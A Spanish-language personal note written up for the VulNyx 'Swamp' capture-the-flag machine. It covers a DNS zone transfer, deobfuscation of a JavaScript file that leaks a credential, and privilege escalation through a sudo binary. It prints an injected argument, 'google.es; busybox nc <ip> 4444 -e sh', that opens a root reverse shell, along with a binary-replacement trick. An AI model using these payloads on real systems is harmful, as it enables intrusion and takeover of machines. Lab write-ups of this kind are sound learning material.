---
tipo: fuente
autor: "VulNyx"
url: "https://vulnyx.com/"
formato: máquina
leido: 
aliases:
  - VulNyx Swamp
  - Swamp
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnyx-swamp

## De qué va

Máquina **Swamp** de VulNyx (Linux, Fácil). Cadena **web → root**: una **transferencia de zona DNS** revela subdominios, un **JS ofuscado** filtra una pass, y el privesc es un binario de sudo con **command injection** (o borrado del binario escribible).

## Cadena en una línea

`nmap` → 53 (BIND) + 80 → **AXFR** `dig axfr swamp.nyx` filtra subdominios → `farfaraway.swamp.nyx` → **JS ofuscado** (`script.min.js`) → unpack/beautify → `Password: <base64>` → `shrek:putopesaoelasno` → SSH → `sudo /home/shrek/header_checker` corre `curl` → **command injection** (`--url "x; busybox nc ..."`) → root. Alternativa: borrar el binario (dir propio) y reemplazarlo.

## Foothold — AXFR → JS ofuscado

> **Técnica:** [[MOC - DNS]] · [[DNS - transferencia de zona (AXFR)]] · [[JavaScript ofuscado - deobfuscation]]
>
> 1. `dig axfr swamp.nyx @<ip>` → **AXFR permitida** (`allow-transfer { any; }`) → subdominios. El útil: `farfaraway.swamp.nyx`.
> 2. `script.min.js` está **ofuscado** (packer). Lo paso por un unpacker + beautify → entre el ruido: `Password: c2hyZWs6...` (base64) → `shrek:putopesaoelasno`.
> 3. **Confirma:** `ssh shrek@...`; `user.txt`.

^foothold

## Root — command injection en binario de sudo

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[MOC - Command injection]] · [[Command injection - matriz de referencia]]
>
> 1. `sudo -l` → `NOPASSWD: /home/shrek/header_checker`. El binario corre `curl -I ... <url>` sin sanear la URL.
> 2. **Inyección:** `sudo ./header_checker --url "google.es; busybox nc <ip> 4444 -e sh"` → el `; ` encadena mi comando como root.
> 3. **Alternativa (binario escribible):** `shrek` es dueño de `/home/shrek`, así que puede **borrar y reemplazar** `header_checker` con `echo '/bin/bash -p' > header_checker`.
> 4. **Confirma:** shell root; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[DNS - transferencia de zona (AXFR)]] · [[JavaScript ofuscado - deobfuscation]] · [[Command injection - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnyx-swamp`)
- [ ] Candidato a fila de matriz (`[[Enumeración de privesc Linux - matriz de referencia]]`): **binario de sudo escribible por el usuario** → borrarlo y reemplazarlo (dueño del directorio). Variante del command injection.

## Notas

Fácil pero con dos detalles. El **AXFR** (`allow-transfer { any; }`) vuelca el mapa de subdominios — primer check ante un 53 abierto. El binario de sudo es una **trampa de PATH hijacking**: el autor puso `curl` como SUID para distraer, pero el vector real es **command injection** en la URL (sin sanitizar `;`) o, más simple, **reemplazar el binario** porque está en un directorio que poseés.
